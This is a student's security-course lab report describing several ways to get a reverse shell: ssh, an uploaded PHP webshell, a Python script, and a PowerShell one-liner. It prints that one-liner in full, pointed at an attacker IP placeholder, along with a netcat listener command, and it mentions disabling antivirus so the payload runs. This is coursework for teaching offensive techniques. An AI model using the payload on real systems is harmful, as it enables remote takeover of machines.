Kalvin Zachhuber
Professor Paligu
SEC 335
10-29-2024

In this lab we learned a few different ways to invoke a reverse shell, the ways we used were via an ssh connection (FIGURE 1), a uploaded php file on a third party website (FIGURE 2), a cmd windows line (FIGURE 3) and finally via a python3 script (FIGURE 4).


![image](https://github.com/user-attachments/assets/ac486904-1a8c-458d-a3a3-a9f34b531bdd)
**FIGURE 1**


![image](https://github.com/user-attachments/assets/2db213da-8475-4621-8f81-21b44de3f945)
**FIGURE 2.1**

![image](https://github.com/user-attachments/assets/24822c74-fcc4-434b-845f-377c5112d043)
**FIGURE 2.2**


First, create a script to be uploaded to the website, we uploaded this one by using FTP. We than invoked it by first creating our listener on the kali box with **nc -nlvp 4449**, and activated the webshell by loading my uploaded file on the website.


**powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535\|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 \| Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"**

**FIGURE 3**

![image](https://github.com/user-attachments/assets/65505469-63bb-413b-a7ab-0c7eb206751b)

**FIGURE 3.1**

We than ran this command on our windows box via cmd, after disabling the antivirus software by disabling realtime protection as seen in figure 3.1


![image](https://github.com/user-attachments/assets/52be86d0-fe00-43e2-acbf-633ad4ed5d7e)
**FIGURE 4**

![image](https://github.com/user-attachments/assets/b08e9b6e-d2f1-4246-a2df-169d1f14c2a8)
**FIGURE 4.1**


Finally, to connect a reverse shell by a python script, I used something similar to the following code on [this](https://gist.github.com/lucasgates/0c6330c582d0ccf52fad129d5e7e9de7) github. I than ran it from my rocky box and was able to connect back to my kali machine.


[Link](https://docs.google.com/document/d/1y3a0RYM3Qc9A6K7sKeAfZTP0Sl2aENlmFlqKVNrMr70/edit?usp=sharing) to my submission document. 

[Link ](https://champlain.instructure.com/courses/2276622/assignments/35349770) to my lab document

This lab was a little tricky at times but more or less understandable, I had some problems understanding the second deliverable but after a brief explanation from the professor I was able to grasp what it was asking. I think I could use a little more instruction on things like script execution and how the second deliverable was able to work through, but otherwise I found this lab very interesting and educational. 



